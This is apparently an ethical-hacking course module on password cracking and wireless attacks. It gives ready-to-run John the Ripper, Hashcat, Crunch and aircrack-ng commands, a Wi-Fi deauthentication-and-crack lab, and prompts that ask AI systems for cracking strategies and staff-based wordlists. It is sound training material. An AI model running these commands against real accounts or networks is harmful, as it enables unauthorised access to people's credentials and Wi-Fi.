# Module 06: Password & Wireless Attacks

> **⏱️ Estimated Time:** 2-3 Weeks | **🎯 Level:** Intermediate | **📦 Kali Category:** Password Attacks + Wireless Attacks

---

## 🧠 PART 1: THEORY

### 6.1 How Password Attacks Work

Passwords are the most common authentication method — and the weakest link in many systems.

```
┌──────────────────────────────────────────────────┐
│              PASSWORD ATTACK CHAIN               │
├──────────────────────────────────────────────────┤
│  1. GET THE HASH                                 │
│     ├── Dump from SAM/SYSTEM (Windows)           │
│     ├── Extract /etc/shadow (Linux)              │
│     ├── Sniff from network (Responder, LLMNR)    │
│     ├── Database dump                             │
│     └── Kerberoasting (Active Directory)         │
│                                                  │
│  2. CRACK THE HASH                               │
│     ├── Brute-force (try every combination)       │
│     ├── Dictionary attack (common passwords)      │
│     ├── Rainbow tables (pre-computed hashes)      │
│     ├── Rule-based (modify dictionary words)      │
│     └── Hybrid (dictionary + brute-force)         │
│                                                  │
│  3. USE THE PASSWORD                             │
│     ├── Lateral movement                          │
│     ├── Privilege escalation                      │
│     └── Credential stuffing                       │
└──────────────────────────────────────────────────┘
```

#### Hash Types You'll Encounter

| Hash Type | Example | Where Found |
|-----------|---------|-------------|
| **MD5** | `5f4dcc3b5aa765d61d8327deb882cf99` | Old web apps, databases (weak!) |
| **SHA1** | `5baa61e4c9b93f3f0682250b...` | Git commits, older systems |
| **SHA256** | `5e884898da28047151d0e56f...` | Modern web apps |
| **NTLM** | `aad3b435b51404eeaad3b43...` | Windows local accounts |
| **NetNTLMv2** | Challenge-response | Windows network auth |
| **Kerberos TGT** | AS-REP hash | Active Directory |
| **WPA2 PMKID** | Derived from SSID+password | Wi-Fi networks |

---

### 6.2 Password Cracking: John the Ripper vs Hashcat

```
┌─────────────────────┬─────────────────────────┐
│   JOHN THE RIPPER    │       HASHCAT            │
├─────────────────────┼─────────────────────────┤
│ CPU-based            │ GPU-based (MUCH faster)  │
│ Good for small sets  │ Best for large hash dumps│
│ Easy syntax          │ More complex but powerful│
│ Built-in rules       │ Advanced rule engine     │
│ Auto-detects hashes  │ Must specify hash type   │
│ Slower (10K-100K/s)  │ Faster (1M-10M+/s)      │
│ Beginner-friendly    │ Professional standard    │
└─────────────────────┴─────────────────────────┘
```

#### Hashcat Attack Modes

```
-a 0 = Straight (dictionary attack)
-a 1 = Combination (word1 + word2 from two files)
-a 3 = Brute-force (character-by-character)
-a 6 = Hybrid (dictionary + mask)
-a 7 = Hybrid (mask + dictionary)
-a 9 = Association (single word from each list)
```

---

### 6.3 Wordlist Generation

A good wordlist is the difference between cracking nothing and cracking everything.

#### Wordlist Strategy

```
1. START with public wordlists:
   - rockyou.txt (14 million passwords)
   - SecLists (comprehensive collection)

2. CUSTOMIZE for your target:
   - Company name, products, locations
   - Employee names, birthdays
   - Local sports teams, culture

3. APPLY rules:
   - Append numbers/symbols
   - Leetspeak (password → p@$$w0rd)
   - Case variations

4. GENERATE with masks:
   - TargetPattern?min?max?charset
   - Example: Company2024! (Company + 4 digits + special)
```

---

### 6.4 Wi-Fi Security & Attacks

#### Wi-Fi Security Evolution

```
WEP  (1999) → BROKEN in minutes
WPA  (2003) → TKIP, vulnerable
WPA2 (2004) → AES-CCMP, still vulnerable to PMKID/handshake attacks
WPA3 (2018) → SAE (Dragonfly), more secure, harder to attack
```

#### Wi-Fi Attack Chain

```
1. ENABLE MONITOR MODE
   airmon-ng start wlan0

2. DISCOVER NETWORKS
   airodump-ng wlan0mon
   → Note: BSSID, channel, ESSID, clients

3. TARGET SPECIFIC NETWORK
   airodump-ng -c <channel> --bssid <BSSID> -w capture wlan0mon

4. CAPTURE HANDSHAKE (two methods)
   a) Wait for client to connect naturally
   b) Deauth attack to force reconnection:
      aireplay-ng -0 10 -a <BSSID> -c <CLIENT> wlan0mon

5. CRACK THE HANDSHAKE
   aircrack-ng -w wordlist.txt capture-01.cap
   → OR use PMKID attack (faster, no clients needed)
   hcxdumptool + hcxpcaptool + hashcat
```

---

## 🔨 PART 2: PRACTICE

### Lab 6.1: John the Ripper — Hash Cracking

```bash
# Create a test hash file
echo "testuser:$(echo -n 'password123' | md5sum | cut -d' ' -f1)" > hashes.txt

# Let John auto-detect the hash type
john hashes.txt

# Show cracked passwords
john --show hashes.txt

# Use a specific wordlist
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Crack Linux shadow file (combine first)
unshadow /etc/passwd /etc/shadow > combined.txt
john combined.txt

# Crack a zip file
zip2john secret.zip > zip_hash.txt
john zip_hash.txt
```

### Lab 6.2: Hashcat — GPU-Powered Cracking

```bash
# Hashcat format: hashcat -m <hash_type_id> -a <attack_mode> <hashfile> <wordlist>

# MD5 dictionary attack
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

# NTLM with rules
hashcat -m 1000 -a 0 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Brute-force 8-char lowercase
hashcat -m 0 -a 3 hashes.txt ?l?l?l?l?l?l?l?l

# Mask attack: "Company" + 4 digits
hashcat -m 0 -a 3 hashes.txt Company?d?d?d?d

# WPA2 handshake
hashcat -m 22000 capture.hc22000 wordlist.txt

# Show results
hashcat --show hashes.txt
```

#### Hashcat Mask Characters

```
?l = abcdefghijklmnopqrstuvwxyz
?u = ABCDEFGHIJKLMNOPQRSTUVWXYZ
?d = 0123456789
?s = !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
?a = ?l?u?d?s (all)
?h = 0123456789abcdef
?H = 0123456789ABCDEF
```

### Lab 6.3: Crunch — Custom Wordlist Generation

```bash
# Generate all 6-char combinations of lowercase+digits
crunch 6 6 -f /usr/share/crunch/charset.lst mixalpha-numeric -o words.txt

# Company-specific wordlist
crunch 8 8 -t Company%% -o company_words.txt
# Company00, Company01, ... Company99

# Pattern-based generation
crunch 10 10 -t @@@@####^^ -o patterns.txt
# @ = lowercase, # = digit, ^ = symbol

# Pipe directly to hashcat (no file)
crunch 8 8 abcdef123456 | hashcat -m 0 -a 0 hashes.txt
```

### Lab 6.4: Wi-Fi Cracking (Lab Setup)

```bash
# FIRST: Create a practice Wi-Fi network you OWN
# Use an old router or create a hotspot from your phone
# NEVER test on networks you don't own!

# Step 1: Check wireless interface
iwconfig
# Note interface name (likely wlan0)

# Step 2: Kill interfering processes
sudo airmon-ng check kill

# Step 3: Enable monitor mode
sudo airmon-ng start wlan0
# Creates wlan0mon interface

# Step 4: Scan for networks
sudo airodump-ng wlan0mon
# Note your practice network: BSSID, channel

# Step 5: Target your network
sudo airodump-ng -c <CHANNEL> --bssid <BSSID> -w capture wlan0mon

# Step 6: In another terminal, force deauth
sudo aireplay-ng -0 10 -a <BSSID> wlan0mon
# Watch first terminal for "WPA handshake: [BSSID]"

# Step 7: Crack the handshake
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap

# Step 8: Cleanup
sudo airmon-ng stop wlan0mon
sudo service NetworkManager restart
```

### Lab 6.5: Password Audit Script

```python
#!/usr/bin/env python3
"""Extract and analyze password hashes from various sources"""
import subprocess
import sys
import hashlib

def check_password_strength(password):
    """Analyze a single password's strength"""
    issues = []
    if len(password) < 8:
        issues.append("Too short (< 8 chars)")
    if len(password) < 12:
        issues.append("Consider 12+ characters")
    if not any(c.isupper() for c in password):
        issues.append("Missing uppercase")
    if not any(c.islower() for c in password):
        issues.append("Missing lowercase")
    if not any(c.isdigit() for c in password):
        issues.append("Missing digits")
    if not any(c in "!@#$%^&*" for c in password):
        issues.append("Missing special characters")
    
    # Check against common passwords
    common = ['password', '123456', 'qwerty', 'admin', 'welcome', 
              'letmein', 'monkey', 'dragon', 'master', 'login']
    if password.lower() in common:
        issues.append("In top 10 common passwords!")
    
    return issues

if __name__ == "__main__":
    # This is a template - extend for your specific audit needs
    pwd = sys.argv[1] if len(sys.argv) > 1 else "test"
    issues = check_password_strength(pwd)
    if issues:
        print(f"[!] Password issues: {', '.join(issues)}")
    else:
        print("[+] Password looks strong!")
```

---

## 🤖 PART 3: AI TOOLS, PROMPTS & SHORTCUTS

### 6.1 AI Prompts for Password Security

#### Prompt: Hash Identifier & Cracking Strategy
```
I found this hash. Identify the hash type and give me the cracking strategy:
Hash: [PASTE HASH]

1. What hash type is this? (Be specific: MD5, SHA1, bcrypt, NTLM, etc.)
2. What tools can crack it? (John, Hashcat, both?)
3. Exact commands for both John and Hashcat
4. What wordlist would work best?
5. What rules should I apply?
6. What hashcat mode number (-m) should I use?
7. Estimated cracking time on a single GPU
```

#### Prompt: Custom Wordlist Generator
```
Generate a custom wordlist for this target:
- Company: Acme Corp, based in Austin, TX
- Founded: 2010
- Products: WidgetPro, DataFlow
- CEO: Sarah Johnson
- Employees (known): Mike Chen, Lisa Park

Include:
1. Company names with variations
2. Product names with year suffixes
3. Location variations
4. Common patterns employees might use
5. Seasonal passwords (Summer2024!, Winter2024!)
6. Sports teams (Texas Longhorns, etc.)

Format: one password per line, 50+ entries.
```

#### Prompt: Wi-Fi Attack Troubleshooter
```
I'm trying to capture a WPA2 handshake but having issues.
Here's what happened:
[PASTE TERMINAL OUTPUT]

1. Diagnose the problem (interface not in monitor mode? wrong channel? 
   driver issue?)
2. What commands do I need to fix this?
3. Alternative attack methods (PMKID vs handshake capture)
4. How to verify my wireless card supports monitor mode
```

### 6.2 AI-Generated Wordlists

```bash
# Use AI to generate targeted wordlist rules
# Prompt: "Generate 20 hashcat rules for passwords based on 
# seasons (Spring, Summer, Fall, Winter) + years. Format as hashcat rules."

# AI can generate masks based on password policies
# Prompt: "A company requires: 8+ chars, uppercase, lowercase, digit.
# Generate the top 10 most common Hashcat masks that match this policy."
```

### 6.3 Password Cracking AI Tools

| Tool | Description | Budget |
|------|------------|--------|
| **Hashcat** | GPU cracking (has built-in AI-like rule engine) | 🆓 Free |
| **John the Ripper** | CPU cracking, easy syntax | 🆓 Free |
| **Crunch** | Custom wordlist generation | 🆓 Free |
| **CUPP** (Common User Password Profiler) | AI-like password profiling | 🆓 Free |
| **Crunch + AI** | AI helps design wordlist patterns | 🆓 Free |
| **SecLists** | Massive wordlist collection | 🆓 Free |
| **OnlineHashCrack** | Free online hash cracking service | 🆓 Free |
| **Hashkiller** | Online hash lookup | 🆓 Free |

---

## 📋 Module 06 Checklist

- [ ] Understand different hash types and where they're found
- [ ] Can crack MD5/NTLM/SHA hashes with John and Hashcat
- [ ] Understand the difference between CPU and GPU cracking
- [ ] Can generate custom wordlists with Crunch
- [ ] Have cracked at least 10 hashes from hash-identifier practice
- [ ] Understand Wi-Fi security (WEP → WPA3 evolution)
- [ ] Successfully captured a WPA2 handshake (in a lab!)
- [ ] Cracked a WPA2 password with aircrack-ng
- [ ] Used AI to generate targeted wordlists

---

## 📚 Module 06 Resources

| Resource | Link |
|----------|------|
| Hashcat Wiki (Comprehensive) | [hashcat.net/wiki](https://hashcat.net/wiki/) |
| SecLists (Wordlists) | [github.com/danielmiessler/SecLists](https://github.com/danielmiessler/SecLists) |
| CrackStation | [crackstation.net](https://crackstation.net/) |
| Hash Examples (All Types) | [hashcat.net/wiki/doku.php?id=example_hashes](https://hashcat.net/wiki/doku.php?id=example_hashes) |
| Aircrack-ng Docs | [aircrack-ng.org](https://www.aircrack-ng.org/) |
| SANS SEC617 Wireless Pen Testing | [sans.org](https://www.sans.org/cyber-security-courses/wireless-penetration-testing-ethical-hacking/) |

**Next:** [Module 07: Network Defense, Forensics & Reporting ➡️](./module-07-defense-forensics.md)
